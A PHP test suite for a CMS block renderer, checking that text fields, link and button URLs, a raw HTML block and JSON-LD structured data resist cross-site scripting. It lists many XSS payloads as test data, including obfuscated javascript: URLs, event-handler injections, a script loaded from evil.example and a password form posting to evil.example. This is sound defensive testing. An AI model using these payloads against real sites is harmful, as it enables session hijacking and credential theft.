<?php

declare(strict_types=1);

use App\Core\Content\Blocks\BlockRenderer;
use App\Core\Content\Blocks\BlockValidator;
use App\Core\Content\Blocks\Media\MediaResolver;
use App\Core\Content\Support\ContentHtmlSanitizer;
use App\Core\Content\Support\JsonLd;
use App\Core\Themes\ThemeManager;
use Tests\Support\Blocks\FakeMediaResolver;

/*
| Cross-site scripting cases for block content (docs/07). Every way in: text fields, rich text,
| link and button URLs, the raw HTML block and structured data.
*/

beforeEach(function (): void {
    app()->setLocale('en');
    config(['walnut.themes.active' => 'default']);
    app(ThemeManager::class)->boot();
    app()->instance(MediaResolver::class, new FakeMediaResolver);
});

/**
 * Renders stored blocks without saving them first: the renderer must not trust stored JSON.
 *
 * @param  array<mixed>  $blocks
 */
function renderStored(array $blocks): string
{
    return app(BlockRenderer::class)->render($blocks)->toHtml();
}

/** Lower case with entities decoded, so a check cannot be fooled by `&#106;` or case. */
function decoded(string $html): string
{
    return strtolower(html_entity_decode($html, ENT_QUOTES | ENT_HTML5));
}

const SCRIPT = '<script>alert(1)</script>';

/**
 * Fails when the HTML contains any of these strings.
 *
 * @param  list<string>  $needles
 */
function expectWithout(string $html, array $needles): void
{
    foreach ($needles as $needle) {
        expect(str_contains($html, $needle))->toBeFalse("Found \"{$needle}\" in: {$html}");
    }
}

/**
 * Text as JSON-LD writes it: each of < > & ' " as a backslash-u escape (docs/07), the rest as is.
 */
function jsonEscaped(string $text): string
{
    $escapes = [];
    foreach (['<', '>', '&', "'", '"'] as $character) {
        $escapes[$character] = '\\'.sprintf('u%04X', ord($character));
    }

    return strtr($text, $escapes);
}

describe('text in every block', function (): void {
    it('is escaped, never markup', function (): void {
        $html = renderStored([
            blockNode('paragraph', ['text' => richText(SCRIPT)]),
            blockNode('heading', ['text' => richText(SCRIPT), 'anchor' => '']),
            blockNode('quote', ['text' => richText(SCRIPT), 'citation' => SCRIPT]),
            blockNode('button', ['label' => SCRIPT, 'url' => '/x']),
            blockNode('cta', ['title' => SCRIPT, 'text' => richText(SCRIPT), 'button_label' => SCRIPT, 'button_url' => '/x']),
            blockNode('faq', ['items' => [['question' => SCRIPT, 'answer' => richText(SCRIPT)]]]),
            blockNode('image', ['media_id' => 1, 'alt' => '"><script>alert(1)</script>', 'caption' => richText(SCRIPT)]),
            blockNode('gallery', ['images' => [['media_id' => 1, 'alt' => '" onerror="alert(1)', 'caption' => SCRIPT]]]),
        ]);

        expect($html)->not->toContain('<script>alert')
            ->and($html)->not->toContain('" onerror="')
            ->and($html)->toContain('&lt;script&gt;alert(1)&lt;/script&gt;');
    });

    it('cannot break out of an attribute', function (): void {
        $html = renderStored([blockNode('video', ['provider' => 'aparat', 'video_id' => 'abC12', 'title' => '" onload="alert(1)'])]);

        expect($html)->toContain('title="&quot; onload=&quot;alert(1)"');
        expectWithout($html, ['" onload="']);
    });
});

describe('link and button URLs', function () {
    $unsafe = [
        'javascript' => 'javascript:alert(1)',
        'upper case' => 'JAVASCRIPT:alert(1)',
        'mixed case' => 'JaVaScRiPt:alert(1)',
        'leading space' => ' javascript:alert(1)',
        'tab inside' => "java\tscript:alert(1)",
        'newline inside' => "java\nscript:alert(1)",
        'null byte' => "java\0script:alert(1)",
        'html entity' => '&#106;avascript:alert(1)',
        'hex entity' => '&#x6A;avascript:alert(1)',
        'percent encoded' => '%6Aavascript:alert(1)',
        'data' => 'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
        'data upper case' => 'DATA:text/html,<script>alert(1)</script>',
        'vbscript' => 'vbscript:msgbox(1)',
        'vbscript mixed case' => 'VbScRiPt:msgbox(1)',
    ];

    it('are refused on save', function (string $url): void {
        $errors = app(BlockValidator::class)->validate([
            blockNode('button', ['label' => 'x', 'url' => $url]),
            blockNode('cta', ['button_label' => 'x', 'button_url' => $url]),
            blockNode('image', ['media_id' => 1, 'link' => $url]),
            blockNode('paragraph', ['text' => [['type' => 'text', 'text' => 'x', 'marks' => [['type' => 'link', 'attrs' => ['href' => $url, 'target' => null]]]]]]),
        ])->errors;

        expect(array_keys($errors))->toBe([
            'content.0.attrs.url', 'content.1.attrs.button_url', 'content.2.attrs.link', 'content.3.attrs.text',
        ]);
    })->with($unsafe);

    it('never reach the page when stored anyway', function (string $url): void {
        $html = renderStored([
            blockNode('button', ['label' => 'x', 'url' => $url]),
            blockNode('cta', ['title' => 't', 'button_label' => 'x', 'button_url' => $url]),
            blockNode('image', ['media_id' => 1, 'link' => $url]),
            blockNode('paragraph', ['text' => [['type' => 'text', 'text' => 'x', 'marks' => [['type' => 'link', 'attrs' => ['href' => $url, 'target' => null]]]]]]),
        ]);

        expectWithout(decoded($html), ['script:', 'data:']);
    })->with($unsafe);

    it('open new tabs with noopener noreferrer', function (): void {
        $html = renderStored([
            blockNode('button', ['label' => 'x', 'url' => 'https://example.com', 'new_tab' => true]),
            blockNode('paragraph', ['text' => [['type' => 'text', 'text' => 'x', 'marks' => [['type' => 'link', 'attrs' => ['href' => 'https://example.com', 'target' => '_blank']]]]]]),
        ]);

        expect(substr_count($html, 'target="_blank" rel="noopener noreferrer"'))->toBe(2);
    });
});

describe('the HTML block', function (): void {
    /**
     * @return array<string, array{string}>
     */
    $attacks = [
        'script tag' => ['<p>ok</p><script>alert(1)</script>'],
        'script in upper case' => ['<SCRIPT SRC=//evil.example/x.js></SCRIPT>'],
        'event handler' => ['<img src="/a.jpg" onerror="alert(1)">'],
        'event handler on body' => ['<body onload="alert(1)"><p>x</p></body>'],
        'svg onload' => ['<svg onload="alert(1)"><circle r="1"/></svg>'],
        'javascript link' => ['<a href="javascript:alert(1)">x</a>'],
        'mixed case javascript' => ['<a href="JaVaScRiPt:alert(1)">x</a>'],
        'entity encoded javascript' => ['<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">x</a>'],
        'tab inside javascript' => ['<a href="java&#x09;script:alert(1)">x</a>'],
        'data link' => ['<a href="data:text/html,<script>alert(1)</script>">x</a>'],
        'vbscript link' => ['<a href="vbscript:msgbox(1)">x</a>'],
        'javascript image' => ['<img src="javascript:alert(1)">'],
        'data image' => ['<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">'],
        'iframe srcdoc' => ['<iframe srcdoc="<script>alert(1)</script>"></iframe>'],
        'iframe javascript' => ['<iframe src="javascript:alert(1)"></iframe>'],
        'style attribute' => ['<p style="background:url(javascript:alert(1))">x</p>'],
        'style element' => ['<style>body{background:url(javascript:alert(1))}</style>'],
        'form' => ['<form action="https://evil.example"><input name="password"></form>'],
        'object' => ['<object data="javascript:alert(1)"></object>'],
        'meta refresh' => ['<meta http-equiv="refresh" content="0;url=javascript:alert(1)">'],
        'broken markup' => ['<img src=x onerror=alert(1)//'],
    ];

    it('is sanitised when saved', function (string $html): void {
        $saved = app(BlockValidator::class)->validate([blockNode('html', ['html' => $html])])->blocks[0]['attrs']['html'];

        $clean = decoded($saved);
        expectWithout($clean, ['<script', 'onerror', 'onload', 'javascript:', 'vbscript:', 'data:', 'srcdoc', 'style', '<form', '<object', '<meta']);
    })->with($attacks);

    it('is sanitised again when rendered, even if stored unsanitised', function (string $html): void {
        $clean = decoded(renderStored([blockNode('html', ['html' => $html])]));

        expectWithout($clean, ['<script', 'onerror', 'onload', 'javascript:', 'vbscript:', 'data:', 'srcdoc', 'style=', '<style']);
    })->with($attacks);

    it('keeps safe markup, https frames and safe links', function (): void {
        $html = app(ContentHtmlSanitizer::class)->sanitize(
            '<h3 class="x">عنوان</h3><table><tr><td>۱</td></tr></table>'
            .'<a href="https://example.com/a" target="_blank">لینک</a><a href="/about">درباره</a><a href="mailto:a@b.ir">ایمیل</a>'
            .'<img src="/media/1.jpg" alt="x"><iframe src="https://maps.example/embed?x=1" title="نقشه" width="600"></iframe>'
            .'<iframe src="http://insecure.example/"></iframe>'
        );

        expect($html)->toContain('<h3 class="x">عنوان</h3>')
            ->toContain('<td>۱</td>')
            ->toContain('href="https://example.com/a"')
            ->toContain('rel="noopener noreferrer"')
            ->toContain('href="/about"')
            // The sanitiser writes @ and = in attributes as entities; browsers read them back.
            ->toContain('href="mailto:a&#64;b.ir"')
            ->toContain('<img src="/media/1.jpg" alt="x" />')
            ->toContain('<iframe src="https://maps.example/embed?x&#61;1" title="نقشه" width="600">')
            ->toContain('<iframe></iframe>');
        // An http frame keeps no source.
        expectWithout($html, ['insecure.example']);
    });

    it('gives the same HTML when sanitised twice, so an unchanged block stays unchanged', function (string $html): void {
        $sanitizer = app(ContentHtmlSanitizer::class);
        $once = $sanitizer->sanitize($html);

        expect($sanitizer->sanitize($once))->toBe($once);
    })->with([
        ['<p>متن <strong>پررنگ</strong> &amp; <a href="/x">لینک</a></p>'],
        ['<table><tr><td>a</td></tr></table><img src="/a.jpg" alt="x"><iframe src="https://a.example/x" title="t"></iframe>'],
        ['<ul><li>a<li>b</ul><p>unclosed'],
    ]);
});

describe('structured data (JSON-LD)', function (): void {
    it('cannot be closed by </script> in a question or answer', function (): void {
        $html = renderStored([blockNode('faq', ['items' => [[
            'question' => '</script><script>alert(1)</script>',
            'answer' => richText('</SCRIPT><img src=x onerror=alert(1)>'),
        ]]])]);

        // The only script tag is the JSON-LD one, and it is closed once.
        expect(substr_count(strtolower($html), '<script'))->toBe(1)
            ->and(substr_count(strtolower($html), '</script>'))->toBe(1)
            ->and($html)->toContain(jsonEscaped('</script><script>alert(1)</script>'));

        preg_match('#<script type="application/ld\+json">(.*?)</script>#s', $html, $match);
        $data = json_decode($match[1] ?? '', true, flags: JSON_THROW_ON_ERROR);
        expect($data['mainEntity'][0]['name'])->toBe('</script><script>alert(1)</script>')
            ->and($data['mainEntity'][0]['acceptedAnswer']['text'])->toBe('</SCRIPT><img src=x onerror=alert(1)>');
    });

    it('escapes tags, ampersands and quotes but keeps Persian readable', function (): void {
        expect(JsonLd::encode(['name' => '<b>"سلام" & \'خداحافظ\'</b>']))
            ->toBe('{"name":"'.jsonEscaped('<b>"سلام" & \'خداحافظ\'</b>').'"}');
    });
});
